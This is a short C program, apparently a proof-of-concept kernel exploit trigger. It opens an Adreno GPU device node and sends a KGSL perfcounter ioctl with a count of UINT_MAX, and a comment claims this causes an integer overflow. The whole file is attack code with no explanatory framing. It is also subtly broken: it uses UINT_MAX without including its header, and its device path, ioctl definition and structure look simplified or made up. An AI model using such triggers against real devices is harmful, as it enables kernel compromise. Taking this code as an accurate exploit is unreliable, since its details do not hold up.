#include <stdio.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <unistd.h>
#include <string.h>

#define IOCTL_KGSL_PERFCOUNTER_QUERY _IOWR('K', 0x01, struct perf_counter_query)

struct perf_counter_query {
    unsigned int size;
    unsigned int count;
};

int main() {
    int fd = open("/dev/msm_adreno", O_RDWR);
    if (fd < 0) {
        perror("Failed to open device");
        return 1;
    }

    struct perf_counter_query query;
    memset(&query, 0, sizeof(query));
    query.count = UINT_MAX; // This will cause an integer overflow

    if (ioctl(fd, IOCTL_KGSL_PERFCOUNTER_QUERY, &query) < 0) {
        perror("IOCTL failed");
    }

    close(fd);
    return 0;
}
